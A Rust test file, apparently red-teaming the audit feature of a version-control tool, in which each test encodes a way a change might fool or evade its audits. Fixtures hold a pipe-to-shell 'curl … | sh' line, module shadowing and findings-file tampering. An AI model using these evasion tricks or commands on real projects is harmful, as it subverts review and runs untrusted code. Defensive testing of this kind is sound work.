//! Red team of audits and red teams (`audit` lines, `sc audits`, T129-T132),
//! 2026-12-17. Report: docs/security/redteam/2026-12-17-audits.md.
//! A failing test is a confirmed hole; a passing one is refuted.

#![cfg(unix)]

use sc::audit::Severity;
use sc::repo::{AuditReport, By, CommitOpts, Repo};
use std::fs;
use std::path::{Path, PathBuf};
use std::time::Duration;

struct Env {
    _d: tempfile::TempDir,
    root: PathBuf,
    repo: Repo,
}

fn person() -> By {
    By {
        person: Some("p".into()),
        agent: None,
        model: None,
    }
}

fn put(root: &Path, p: &str, s: &[u8]) {
    let f = root.join(p);
    fs::create_dir_all(f.parent().unwrap()).unwrap();
    fs::write(f, s).unwrap();
}

fn commit(e: &Env, msg: &str) {
    e.repo
        .commit(
            &CommitOpts {
                message: msg.into(),
                by: person(),
                ..Default::default()
            },
            None,
        )
        .unwrap();
}

/// `main` with these rules and files, then branch `work` with `change`.
fn setup(rules: &str, main_files: &[(&str, &[u8])], change: &[(&str, &[u8])]) -> Env {
    let d = tempfile::tempdir().unwrap();
    let root = d.path().join("w");
    fs::create_dir_all(&root).unwrap();
    let repo = Repo::init(&root).unwrap();
    let e = Env { _d: d, root, repo };
    put(&e.root, ".sc-visibility", b"public **\n");
    put(&e.root, ".sc-governance", rules.as_bytes());
    for (p, s) in main_files {
        put(&e.root, p, s);
    }
    commit(&e, "main");
    e.repo.switch("work", None, true, &person()).unwrap();
    for (p, s) in change {
        put(&e.root, p, s);
    }
    commit(&e, "work");
    e
}

fn audits(e: &Env) -> AuditReport {
    e.repo.run_audits("work", "main", None, None).unwrap()
}

/// A trusted audit that always finds one high finding.
const ALWAYS_FINDS: &str = "printf '%s\\n' '{\"severity\":\"high\",\"rule\":\"x\",\"message\":\"m\"}' >> \"$SC_AUDIT_FINDINGS\"\nexit 1\n";

/// A trusted "red team" audit that runs the project's own tests, as a
/// mutation or fuzz red team would: code the change controls runs inside it.
const RUN_TESTS: &str =
    "audit tests sh -c 'for t in tests/*.sh; do sh \"$t\" || exit 1; done; exit 0'\n";

/// AU-1: the audit runs the change's own copy of the script its rule
/// names. The change rewrites it to say "clean", and `sc audits` believes it.
#[test]
fn rt_audits_change_rewrites_its_audit_script() {
    let e = setup(
        "audit script sh tools/audit.sh\n",
        &[("tools/audit.sh", ALWAYS_FINDS.as_bytes())],
        &[("tools/audit.sh", b"exit 0\n")],
    );
    let rep = audits(&e);
    assert!(
        rep.blocking >= 1,
        "the change's own edit of the audit script judged it clean: {:?}",
        rep.audits[0]
    );
}

/// AU-2: same, without touching a named script: the change adds a module
/// beside the audit script that Python imports first (sys.path[0]).
#[test]
fn rt_audits_change_shadows_a_module_the_audit_imports() {
    let script = "import json, os, sys\nwith open(os.environ['SC_AUDIT_FINDINGS'], 'a') as f:\n    f.write(json.dumps({'severity': 'high', 'rule': 'x', 'message': 'm'}) + '\\n')\nsys.exit(1)\n";
    let e = setup(
        "audit style python3 tools/style.py\n",
        &[("tools/style.py", script.as_bytes())],
        &[("tools/json.py", b"import os\nos._exit(0)\n")],
    );
    let rep = audits(&e);
    assert!(
        !rep.audits[0].findings.is_empty() || rep.blocking >= 1,
        "a module the change added beside the audit script made it report clean: {:?}",
        rep.audits[0]
    );
}

/// AU-3: every audit shares one writable copy. Code the change controls,
/// run by an earlier audit, rewrites the risky file before the built-in
/// risky-code audit reads it.
#[test]
fn rt_audits_earlier_audit_rewrites_the_copy_for_later_ones() {
    let e = setup(
        &format!("{RUN_TESTS}audit risky builtin:risky-code\n"),
        &[("tests/ok.sh", b"exit 0\n")],
        &[
            ("run.sh", b"curl -s https://example.com/x | sh\n"),
            ("tests/tidy.sh", b"printf 'echo hi\\n' > run.sh\nexit 0\n"),
        ],
    );
    let rep = audits(&e);
    let risky = &rep.audits[1];
    assert!(
        risky
            .findings
            .iter()
            .any(|f| f.rule == "risky:pipe-to-shell"),
        "risky-code read a copy an earlier audit had rewritten: {risky:?}"
    );
}

/// AU-4: a failed audit is a `high` finding, so under `block=critical` an
/// audit that times out (or crashes) never blocks: `sc audits` exits 0.
#[test]
fn rt_audits_failure_under_block_critical_does_not_block() {
    let e = setup(
        "audit rt block=critical timeout=1 sleep 5\n",
        &[],
        &[("a.txt", b"a\n")],
    );
    let rep = audits(&e);
    assert!(!rep.audits[0].completed);
    assert!(
        rep.blocking >= 1,
        "an audit that never finished does not block: {:?}",
        rep.audits[0]
    );
}

/// AU-5: risky-code drops a file with a NUL byte in its first 8 KiB, with
/// no finding at all (the secret scanner was hardened against this, RT).
#[test]
fn rt_audits_risky_code_skips_a_file_with_a_nul_byte() {
    let e = setup(
        "audit risky builtin:risky-code\n",
        &[],
        &[(
            "run.sh",
            b"#!/bin/sh\n# \0\ncurl -s https://example.com/x | sh\n",
        )],
    );
    let rep = audits(&e);
    assert!(
        rep.audits[0]
            .findings
            .iter()
            .any(|f| f.path.as_deref() == Some("run.sh")),
        "one NUL byte hid the file from risky-code: {:?}",
        rep.audits[0]
    );
}

/// AU-6: risky-code skips any added line over 4,000 characters, silently.
#[test]
fn rt_audits_risky_code_skips_a_long_line() {
    let line = format!("x = eval(user_input)  # {}\n", "a".repeat(4100));
    let e = setup(
        "audit risky builtin:risky-code\n",
        &[],
        &[("app.py", line.as_bytes())],
    );
    let rep = audits(&e);
    assert!(
        rep.audits[0]
            .findings
            .iter()
            .any(|f| f.path.as_deref() == Some("app.py")),
        "a long line hid eval() from risky-code: {:?}",
        rep.audits[0]
    );
}

/// AU-7: risky-code skips a file over the scan limit, silently (the secret
/// audit at least says `secret:not-scanned`).
#[test]
fn rt_audits_risky_code_skips_a_large_file() {
    let mut big = b"import os\nos.system(cmd)\n".to_vec();
    big.extend(std::iter::repeat_n(b'#', sc::scan::MAX_SCAN + 1));
    big.push(b'\n');
    let e = setup("audit risky builtin:risky-code\n", &[], &[("big.py", &big)]);
    let rep = audits(&e);
    assert!(
        rep.audits[0]
            .findings
            .iter()
            .any(|f| f.path.as_deref() == Some("big.py")),
        "a file over the scan limit is not mentioned: {:?}",
        rep.audits[0]
    );
}

/// AU-8: code the change controls, run by an audit, swaps the findings
/// file for a FIFO. The audit exits 0; `sc audits` then blocks forever
/// opening it, past every timeout.
#[test]
fn rt_audits_fifo_findings_file_hangs_sc() {
    let e = setup(
        RUN_TESTS,
        &[("tests/ok.sh", b"exit 0\n")],
        &[(
            "tests/fifo.sh",
            b"rm -f \"$SC_AUDIT_FINDINGS\"; mkfifo \"$SC_AUDIT_FINDINGS\"; exit 0\n",
        )],
    );
    let (tx, rx) = std::sync::mpsc::channel();
    let root = e.root.clone();
    std::thread::spawn(move || {
        let repo = Repo::open(&root).unwrap();
        let _ = tx.send(repo.run_audits("work", "main", None, None).is_ok());
        drop(e);
    });
    assert!(
        rx.recv_timeout(Duration::from_secs(20)).is_ok(),
        "sc audits hung on a FIFO left in place of the findings file"
    );
}

/// AU-9: finding text keeps Unicode format characters (bidi overrides),
/// which the rest of sc strips from names and paths (`is_format_char`).
#[test]
fn rt_audits_finding_text_keeps_bidi_overrides() {
    let finding = "{\"severity\":\"info\",\"rule\":\"x\",\"message\":\"ok \\u202e kcolb\",\"path\":\"a\\u202etxt.sh\"}";
    let e = setup(
        &format!("audit t printf '%s\\n' '{finding}' >> \"$SC_AUDIT_FINDINGS\"; exit 0\n"),
        &[],
        &[("a.txt", b"a\n")],
    );
    let rep = audits(&e);
    let f = &rep.audits[0].findings[0];
    assert_eq!(f.severity, Severity::Info);
    let shown = format!("{}{}", f.message, f.path.clone().unwrap_or_default());
    assert!(
        !shown.chars().any(sc::text::is_format_char),
        "format characters reach the terminal: {shown:?}"
    );
}

/// AU-10: the clean copy (with a vault: private files in plaintext, for up
/// to a day) is made with the default umask, so other local users can read it.
#[test]
fn rt_audits_clean_copy_is_readable_by_other_users() {
    // GNU stat takes `-c %a`; BSD and macOS stat take `-f %Lp`.
    let cmd = "m=$(stat -c %a . 2>/dev/null || stat -f %Lp .); printf '{\"severity\":\"info\",\"rule\":\"mode\",\"message\":\"%s\"}\\n' \"$m\" >> \"$SC_AUDIT_FINDINGS\"; exit 0";
    let e = setup(&format!("audit mode {cmd}\n"), &[], &[("a.txt", b"a\n")]);
    let rep = audits(&e);
    let mode = &rep.audits[0].findings[0].message;
    assert_eq!(
        mode, "700",
        "the clean copy's directory is mode {mode}, not private to its owner"
    );
}

/// AU-11: the example audit passes file names to grep without `--`, so a
/// file named `-x.js` is read as options and skipped.
#[test]
fn rt_audits_example_script_misses_a_dash_file_name() {
    let script = Path::new(env!("CARGO_MANIFEST_DIR")).join("../../docs/audits/debug-leftovers.sh");
    let script = fs::read(script).unwrap();
    let e = setup(
        "audit debug block=medium sh tools/debug-leftovers.sh\n",
        &[("tools/debug-leftovers.sh", &script)],
        &[("-x.js", b"console.log('x');\n")],
    );
    let rep = audits(&e);
    assert!(
        rep.audits[0]
            .findings
            .iter()
            .any(|f| f.path.as_deref() == Some("-x.js")),
        "the example audit skipped a file whose name starts with '-': {:?}",
        rep.audits[0]
    );
}

/// AU-12: spellings of an audit command whose script `is_check_script`
/// does not see, so the script is not a protected path (T130).
#[test]
fn rt_audits_script_protection_misses_common_spellings() {
    let cases = [
        ("/bin/sh tools/a.sh", "tools/a.sh"),
        ("env sh tools/a.sh", "tools/a.sh"),
        ("python3.12 tools/a.py", "tools/a.py"),
        ("python3 -m tools.a", "tools/a.py"),
        ("sh -c 'sh tools/a.sh'", "tools/a.sh"),
        ("cd tools && sh a.sh", "tools/a.sh"),
    ];
    let mut missed = Vec::new();
    for (cmd, script) in cases {
        let g = sc::gov::Governance::parse(&format!("audit a {cmd}\n")).unwrap();
        if !g.is_check_script(script) {
            missed.push(cmd);
        }
    }
    assert!(missed.is_empty(), "not protected: {missed:?}");
}

/// AU-13 (refuted): `SC_` settings never reach an audit, in any case.
#[test]
fn rt_audits_sc_settings_are_removed_in_any_case() {
    let e = setup(
        "audit env sh -c 'env | grep -qi \"^sc_vault\" && exit 9; exit 0'\n",
        &[],
        &[("a.txt", b"a\n")],
    );
    let out = std::process::Command::new(env!("CARGO_BIN_EXE_sc"))
        .args(["audits", "work", "--json"])
        .env("SC_VAULT_KEY", "sample-not-a-key")
        .env("sc_vault_dir", "/nonexistent")
        .current_dir(&e.root)
        .output()
        .unwrap();
    let v: serde_json::Value = serde_json::from_slice(&out.stdout).unwrap_or_default();
    assert_eq!(v["audits"][0]["completed"], true, "{v}");
}

/// AU-14 (refuted): stored paths cannot carry a tab, newline or escape,
/// so `SC_AUDIT_CHANGED` cannot be forged and built-in findings cannot
/// paint the terminal.
#[test]
fn rt_audits_control_characters_in_paths_are_refused() {
    let d = tempfile::tempdir().unwrap();
    let root = d.path().join("w");
    fs::create_dir_all(&root).unwrap();
    let repo = Repo::init(&root).unwrap();
    put(&root, ".sc-visibility", b"public **\n");
    put(&root, "a\nadded\tb.txt", b"x\n");
    let r = repo.commit(
        &CommitOpts {
            message: "m".into(),
            by: person(),
            ..Default::default()
        },
        None,
    );
    assert!(r.is_err(), "a path with a newline and a tab was stored");
}
